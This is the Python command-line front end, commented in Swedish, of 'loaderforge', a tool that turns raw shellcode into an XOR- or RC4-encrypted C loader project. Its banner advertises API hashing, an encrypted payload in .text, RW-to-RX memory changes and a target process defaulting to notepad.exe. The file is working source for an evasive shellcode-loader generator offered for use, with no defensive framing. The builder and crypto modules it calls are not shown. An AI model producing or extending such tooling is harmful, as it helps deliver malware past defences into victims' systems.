"""CLI för loaderforge: argparse, ASCII-banner, validering, felhantering.

Flaggytan (exakt denna yta):

  --in FIL        (obligatorisk) rå shellcode
  --out-dir DIR   (default: generated-loader)
  --key VÄRDE     hex bytes vid 0x-prefix (t.ex. 0x1F2F3F), annars ASCII-sträng;
                  utelämnad -> os.urandom(16), som skrivs ut i terminalen
  --cipher        xor | rc4 (default: xor)
  --hash-alg      ror13 | crc32 (default: crc32 = referensens algoritm)
  --target        PROCESS (default: notepad.exe)

Fel (saknad/ogiltig --in, okänd flagga, tom payload-fil) -> meddelande på
stderr, exit 1.
"""

import argparse
import os
import sys
from pathlib import Path
from typing import Optional

from . import builder, crypto

BANNER = r"""
     _____
    /     \
   | () () |         L O A D E R F O R G E
    \  ^  /          WhisperLoader-liknande loader-generator
   __|===|__
  / |_|_|_| \       API-hashing . krypterad payload i .text
 |  \_____/  |      RW -> RX . modulariserad C-kod
  \________/

"""


class _ArgumentParser(argparse.ArgumentParser):
    """argparse med exit 1 (istället för 2) och tydliga stderr-meddelanden."""

    def error(self, message):
        self.print_usage(sys.stderr)
        print(f"{self.prog}: fel: {message}", file=sys.stderr)
        sys.exit(1)


def build_arg_parser() -> argparse.ArgumentParser:
    parser = _ArgumentParser(
        prog="loaderforge",
        description="Genererar ett WhisperLoader-likt loader-projekt (C) från rå shellcode.",
    )
    parser.add_argument(
        "--in", dest="in_file", required=True, metavar="FIL",
        help="inputfil med rå shellcode",
    )
    parser.add_argument(
        "--out-dir", dest="out_dir", default="generated-loader", metavar="DIR",
        help="katalog för genererat projekt (default: %(default)s)",
    )
    parser.add_argument(
        "--key", default=None, metavar="VÄRDE",
        help="nyckel: hex bytes vid 0x-prefix (t.ex. 0x1F2F3F) eller ASCII-sträng; "
             "utelämnad -> slumpad 16-byte nyckel",
    )
    parser.add_argument(
        "--cipher", choices=("xor", "rc4"), default="xor",
        help="chiffer (default: %(default)s)",
    )
    parser.add_argument(
        "--hash-alg", dest="hash_alg", choices=("ror13", "crc32"), default="crc32",
        help="API-hash-algoritm (default: %(default)s = referensens CRC-32B)",
    )
    parser.add_argument(
        "--target", default="notepad.exe", metavar="PROCESS",
        help="target-process för loadern (default: %(default)s)",
    )
    return parser


def main(argv: Optional[list] = None) -> int:
    print(BANNER)
    args = build_arg_parser().parse_args(argv)

    in_path = Path(args.in_file)
    if not in_path.is_file():
        print(f"[!] fel: inputfilen '{in_path}' finns inte", file=sys.stderr)
        return 1

    payload = in_path.read_bytes()
    if not payload:
        print(f"[!] fel: payload-filen '{in_path}' är tom", file=sys.stderr)
        return 1

    try:
        key = crypto.parse_key(args.key)
    except ValueError as exc:
        print(f"[!] fel: ogiltig --key: {exc}", file=sys.stderr)
        return 1

    if key is None:
        key = os.urandom(16)
        print(f"[i] slumpad nyckel: 0x{key.hex().upper()}")
    elif args.key.strip().lower().startswith("0x"):
        print(f"[i] nyckel (hex): 0x{key.hex().upper()}")
    else:
        print(f"[i] nyckel (ASCII): {args.key!r}")

    encrypted = crypto.encrypt_for(payload, key, args.cipher)
    if len(encrypted) != len(payload):
        print("[!] fel: krypterad längd skiljer sig från originalet", file=sys.stderr)
        return 1

    written = builder.build(
        payload=encrypted,
        key=key,
        cipher=args.cipher,
        hash_alg=args.hash_alg,
        target=args.target,
        out_dir=Path(args.out_dir),
    )

    print(f"[+] payload: {len(payload)} bytes -> {args.cipher} "
          f"({len(encrypted)} krypterade bytes)")
    print(f"[+] hash-algoritm: {args.hash_alg} | target-process: {args.target}")
    print(f"[+] skrev {len(written)} filer till '{args.out_dir}':")
    for path in written:
        print(f"      {path}")
    print("[i] kompilera: kör build.bat i en x64 VS Developer Command Prompt")
    return 0
